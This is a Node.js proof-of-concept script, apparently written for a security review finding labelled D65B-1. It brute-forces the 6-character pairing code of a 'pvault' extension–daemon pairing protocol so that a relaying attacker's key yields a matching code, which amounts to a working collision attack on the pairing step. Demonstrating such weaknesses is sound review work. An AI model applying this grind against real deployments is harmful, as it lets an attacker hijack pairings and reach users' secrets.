// D65 review B, finding D65B-1: full 6-character grind of the pairing code by a relay.
// Usage: node scripts/d65b-grind.mjs [workers]
// Picks random keys E (extension), D (daemon), M (attacker) and the daemon's real (pid, nonce), computes
// the code the daemon's prompt expects for M, then searches pid' (nonce' = 0) so the extension's code for
// E equals it. Prints the pid', the two codes and the time.
import { createHash, generateKeyPairSync, randomBytes } from "node:crypto";
import { Worker, isMainThread, parentPort, workerData } from "node:worker_threads";
import { availableParallelism } from "node:os";

const LABEL = Buffer.from("pvault/v1/nm-pair\0");
const CROCK = "0123456789ABCDEFGHJKMNPQRSTVWXYZ";
function code(h) {
  // first 30 bits → 6 chars
  const v = (h[0] << 22) | (h[1] << 14) | (h[2] << 6) | (h[3] >> 2);
  let s = "";
  for (let i = 5; i >= 0; i--) s += CROCK[(v >>> (i * 5)) & 31];
  return s;
}
const key = () => {
  const spki = generateKeyPairSync("ec", { namedCurve: "P-256" }).publicKey.export({ format: "der", type: "spki" });
  return spki.subarray(spki.length - 65);
};

if (isMainThread) {
  const n = Number(process.argv[2] ?? availableParallelism());
  const E = key(), D = key(), M = key();
  const pid = randomBytes(16), nonce = randomBytes(32);
  const target = code(createHash("sha256").update(LABEL).update(M).update(D).update(pid).update(nonce).digest());
  const t0 = Date.now();
  const ws = [];
  for (let w = 0; w < n; w++) {
    const worker = new Worker(new URL(import.meta.url), { workerData: { E, D, target, w, n } });
    ws.push(worker);
    worker.on("message", (m) => {
      const pid2 = Buffer.from(m.pid);
      const shown = code(createHash("sha256").update(LABEL).update(E).update(D).update(pid2).update(Buffer.alloc(32)).digest());
      console.log(JSON.stringify({ daemonPromptCode: target, extensionShows: shown, pid2: pid2.toString("hex"), tries: m.tries, workers: n, seconds: (Date.now() - t0) / 1000 }));
      for (const x of ws) void x.terminate();
    });
  }
} else {
  const { E, D, target, w, n } = workerData;
  const base = createHash("sha256").update(LABEL).update(Buffer.from(E)).update(Buffer.from(D));
  const pid = Buffer.alloc(16);
  const zero = Buffer.alloc(32);
  pid.writeUInt32BE(w, 4);
  for (let i = 0; ; i++) {
    pid.writeUInt32BE(i, 0);
    if (code(base.copy().update(pid).update(zero).digest()) === target) {
      parentPort.postMessage({ pid: Uint8Array.from(pid), tries: i * n });
      break;
    }
  }
}
